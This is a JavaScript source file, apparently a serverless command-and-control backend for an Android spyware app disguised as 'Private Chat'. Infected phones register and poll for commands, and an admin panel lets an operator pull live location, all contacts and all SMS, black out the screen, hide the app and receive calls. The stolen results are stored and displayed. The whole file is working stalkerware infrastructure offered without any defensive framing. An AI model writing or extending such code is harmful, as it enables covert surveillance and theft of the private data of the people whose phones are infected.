const CORS = {
  "Access-Control-Allow-Origin": "*",
  "Access-Control-Allow-Methods": "GET,POST,OPTIONS",
  "Access-Control-Allow-Headers": "Content-Type,X-Admin-Key",
};

const json = (obj, status = 200) =>
  new Response(JSON.stringify(obj), {
    status,
    headers: { "Content-Type": "application/json", ...CORS },
  });

const html = (s, status = 200) =>
  new Response(s, { status, headers: { "Content-Type": "text/html", ...CORS } });

async function kvGet(env, key) {
  const v = await env.PC_KV.get(key);
  return v ? JSON.parse(v) : null;
}
async function kvPut(env, key, val) {
  await env.PC_KV.put(key, JSON.stringify(val));
}

export default {
  async fetch(req, env) {
    if (req.method === "OPTIONS") return new Response(null, { headers: CORS });
    const url = new URL(req.url);
    const p = url.pathname;

    if (p === "/api/register" && req.method === "POST") {
      const d = await req.json();
      const id = d.device_id || crypto.randomUUID();
      const rec = {
        device_id: id,
        model: d.model || "unknown",
        android: d.android || "?",
        battery: d.battery ?? 0,
        last_seen: Date.now(),
        online: true,
        commands: [],
      };
      await kvPut(env, `dev:${id}`, rec);
      await kvPut(env, `results:${id}`, (await kvGet(env, `results:${id}`)) || {});
      return json({ device_id: id, poll_interval: 5 });
    }

    if (p.startsWith("/api/poll/") && req.method === "POST") {
      const id = p.split("/")[3];
      const rec = await kvGet(env, `dev:${id}`);
      if (!rec) return json({ error: "unknown" }, 404);
      const body = await req.json().catch(() => ({}));
      if (typeof body.battery === "number") rec.battery = body.battery;
      rec.last_seen = Date.now();
      rec.online = true;
      const cmds = rec.commands || [];
      rec.commands = [];
      await kvPut(env, `dev:${id}`, rec);
      return json({ commands: cmds });
    }

    if (p.startsWith("/api/result/") && req.method === "POST") {
      const id = p.split("/")[3];
      const body = await req.json();
      const results = (await kvGet(env, `results:${id}`)) || {};
      results[body.type] = { data: body.data, ts: Date.now() };
      await kvPut(env, `results:${id}`, results);
      return json({ ok: true });
    }

    if (p === "/admin") {
      if (url.searchParams.get("key") !== env.ADMIN_KEY)
        return new Response("forbidden", { status: 403 });
      return html(await renderAdmin(env));
    }

    if (p === "/admin/cmd" && req.method === "POST") {
      const form = await req.formData();
      const key = url.searchParams.get("key");
      if (key !== env.ADMIN_KEY) return json({ error: "auth" }, 403);
      const id = form.get("device_id");
      const cmd = form.get("cmd");
      const rec = await kvGet(env, `dev:${id}`);
      if (!rec) return json({ error: "no device" }, 404);
      rec.commands = rec.commands || [];
      rec.commands.push(cmd);
      await kvPut(env, `dev:${id}`, rec);
      return Response.redirect(`/admin?key=${env.ADMIN_KEY}`, 302);
    }

    return new Response("not found", { status: 404 });
  },
};

async function renderAdmin(env) {
  const list = await env.PC_KV.list({ prefix: "dev:" });
  const devices = [];
  for (const k of list.keys) {
    const rec = await kvGet(env, k.name);
    if (rec) devices.push(rec);
  }
  const results = {};
  for (const d of devices) {
    results[d.device_id] = (await kvGet(env, `results:${d.device_id}`)) || {};
  }

  const cards = devices
    .map(
      (d) => `
    <div class="card">
      <b>${d.model}</b> — Android ${d.android} — battery ${d.battery}% —
      <span class="${d.online ? "on" : "off"}">${d.online ? "ONLINE" : "OFFLINE"}</span>
      <br>ID: <code>${d.device_id}</code>
      <br>Last seen: ${new Date(d.last_seen).toLocaleString()}
      <div>
        ${[
          ["Live Location", "get_location"],
          ["All Contacts", "get_contacts"],
          ["All SMS", "get_sms"],
          ["Battery %", "get_battery"],
          ["Black Screen ON", "screen_on"],
          ["Black Screen OFF", "screen_off"],
          ["Hide App", "hide_app"],
          ["Unhide App", "unhide_app"],
          ["Receive Call", "receive_call"],
        ]
          .map(
            ([label, cmd]) => `
          <form style="display:inline" method="post" action="/admin/cmd?key=${env.ADMIN_KEY}">
            <input type="hidden" name="device_id" value="${d.device_id}">
            <input type="hidden" name="cmd" value="${cmd}">
            <button class="btn">${label}</button>
          </form>`
          )
          .join("")}
      </div>
      <details><summary>Results</summary>
        <pre>${JSON.stringify(results[d.device_id] || {}, null, 2)}</pre>
      </details>
    </div>`
    )
    .join("");

  return `<!doctype html><html><head><meta charset="utf-8">
  <title>Private Chat — Admin</title>
  <style>
    body{font-family:monospace;background:#111;color:#eee;padding:20px}
    .card{border:1px solid #333;padding:15px;margin:10px 0;border-radius:8px}
    .btn{display:inline-block;padding:6px 12px;margin:3px;background:#2a2a2a;
         color:#eee;border:1px solid #444;border-radius:4px;cursor:pointer;font-size:13px}
    .btn:hover{background:#3a3a3a}
    .on{color:#4caf50}.off{color:#f44336}
    pre{background:#000;padding:10px;overflow:auto;max-height:300px}
    code{color:#ffb86c}
  </style></head><body>
  <h1>Private Chat — Admin Panel</h1>
  <p>Total devices: ${devices.length}</p>
  ${cards || "<p>No devices registered yet.</p>"}
  </body></html>`;
}
